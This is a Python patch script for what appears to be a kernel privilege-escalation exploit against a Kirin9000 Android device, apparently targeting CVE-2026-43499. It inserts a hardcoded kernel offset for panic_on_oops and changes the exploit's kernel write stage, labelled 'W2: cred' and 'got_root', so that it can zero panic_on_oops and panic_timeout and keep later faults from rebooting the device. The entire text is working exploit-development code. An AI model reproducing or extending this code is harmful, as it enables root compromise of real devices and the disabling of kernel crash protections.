"""Make the first write clear panic_on_oops (and the adjacent panic_timeout)
so a later BUG_ON/page-fault stops rebooting the device."""

p = r'E:\Kirin9000-43499\ghostlock-app\src\core\kernel\target.h'
s = open(p, encoding='utf-8').read()
if 'PANIC_ON_OOPS_OFF' not in s:
    s = s.replace('    inline constexpr unsigned long long BOOT_ID_DATA_OFF = 0x03b5e6f0ULL;',
                  '    inline constexpr unsigned long long BOOT_ID_DATA_OFF = 0x03b5e6f0ULL;\n\n'
                  '    /* panic_on_oops (int) with panic_timeout (int) right behind it: one\n'
                  '     * 8-byte zero write disables both, so later faults/BUG_ON()s stop\n'
                  '     * rebooting the device and the run can be observed. */\n'
                  '    inline constexpr unsigned long long PANIC_ON_OOPS_OFF = 0x036fd318ULL;', 1)
    open(p, 'w', encoding='utf-8', newline='\n').write(s)

p2 = r'E:\Kirin9000-43499\ghostlock-app\src\core\session\backend\cve_2026_43499_backend.cpp'
b = open(p2, encoding='utf-8').read()
old = """        const uintptr_t w2_target =
                std::getenv("GLK_TARGET_BOOTID") != nullptr
                    ? session.addresses.data_alias(
                              ghostlock::kernel::KIMAGE_TEXT_BASE +
                              ghostlock::kernel::BOOT_ID_DATA_OFF)
                    : session.addresses.data_alias(
                              ghostlock::kernel::KIMAGE_TEXT_BASE +
                              ghostlock::kernel::ASHMEM_MISC_FOPS_OFF);
        Status got_root = retry_write_stage<M>(
                session, "W2: cred", w2_target, 2,"""
new = """        const bool clear_panic = std::getenv("GLK_CLEAR_PANIC") != nullptr;
        const uintptr_t w2_target =
                clear_panic
                    ? session.addresses.data_alias(
                              ghostlock::kernel::KIMAGE_TEXT_BASE +
                              ghostlock::kernel::PANIC_ON_OOPS_OFF)
                    : (std::getenv("GLK_TARGET_BOOTID") != nullptr
                           ? session.addresses.data_alias(
                                     ghostlock::kernel::KIMAGE_TEXT_BASE +
                                     ghostlock::kernel::BOOT_ID_DATA_OFF)
                           : session.addresses.data_alias(
                                     ghostlock::kernel::KIMAGE_TEXT_BASE +
                                     ghostlock::kernel::ASHMEM_MISC_FOPS_OFF));
        /* mode 1 == WriteMode::Zero (value 0), 2 == Credential */
        const int32_t w2_mode = clear_panic ? 1 : 2;
        Status got_root = retry_write_stage<M>(
                session, "W2: cred", w2_target, w2_mode,"""
assert old in b
b = b.replace(old, new, 1)
open(p2, 'w', encoding='utf-8', newline='\n').write(b)
print('GLK_CLEAR_PANIC wired: zero write to panic_on_oops|panic_timeout')
